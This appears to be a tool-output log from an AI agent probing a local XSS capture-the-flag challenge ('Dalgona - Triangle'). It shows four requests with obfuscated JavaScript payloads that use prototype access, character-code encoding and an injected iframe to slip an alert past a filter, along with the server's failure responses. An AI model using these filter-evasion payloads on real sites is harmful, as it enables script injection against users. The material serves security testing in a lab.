            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="window.onerror=null;Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))">
                </form>
            </div>
        </div>
    </html>

Keyword Match [solution-text]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                        ^~~~~~~~~~~~~~                                                                                                                                                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="window.onerror=null;Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))">
  24 |                 </form>
  25 |             </div>


--- Request #4 ---
URL: http://127.0.0.1:32810/page?name=Object.getOwnPropertyDescriptor%28Object.getPrototypeOf%28window%29%2CString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%29
Path: /page?name=Object.getOwnPropertyDescriptor%28Object.getPrototypeOf%28window%29%2CString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%29
HTTPS: false
Status: 200
Size: 1002 bytes
Duration: 5032ms
request #4 packet (preview):
GET /page?name=Object.getOwnPropertyDescriptor%28Object.getPrototypeOf%28window%29%2CString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%29 HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3477759278.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 11:54:53 GMT
Content-Length: 1002


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="Object.getOwnPropertyDescriptor(Object.getPrototypeOf(window),String.fromCharCode(97,108,101,114,116))">
                </form>
            </div>
        </div>
    </html>

Keyword Match [solution-text]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                        ^~~~~~~~~~~~~~                                                                                                                 
  23 |                     <input type=text name=name placeholder="Enter your name..." value="Object.getOwnPropertyDescriptor(Object.getPrototypeOf(window),String.fromCharCode(97,108,101,114,116))">
  24 |                 </form>
  25 |             </div>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=Object.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29 | 200 | 1078 | 2202ms | 
2 | /page?name=var+f%3Ddocument.createElement%28String.fromCharCode%28105%2C102%2C114%2C97%2C109%2C101%29%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28String.fromCharCode%2888%2C83%2C83%29%29 | 200 | 1155 | 2219ms | 
3 | /page?name=window.onerror%3Dnull%3BObject.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29 | 200 | 1098 | 4273ms | 
4 | /page?name=Object.getOwnPropertyDescriptor%28Object.getPrototypeOf%28window%29%2CString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%29 | 200 | 1002 | 5032ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[200:4]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/33_do_http_request_xss_prototype_alert_bypass/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/33_do_http_request_xss_prototype_alert_bypass/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/33_do_http_request_xss_prototype_alert_bypass/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/33_do_http_request_xss_prototype_alert_bypass/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/33_do_http_request_xss_prototype_alert_bypass/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/33_do_http_request_xss_prototype_alert_bypass/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/33_do_http_request_xss_prototype_alert_bypass/manifest.json)
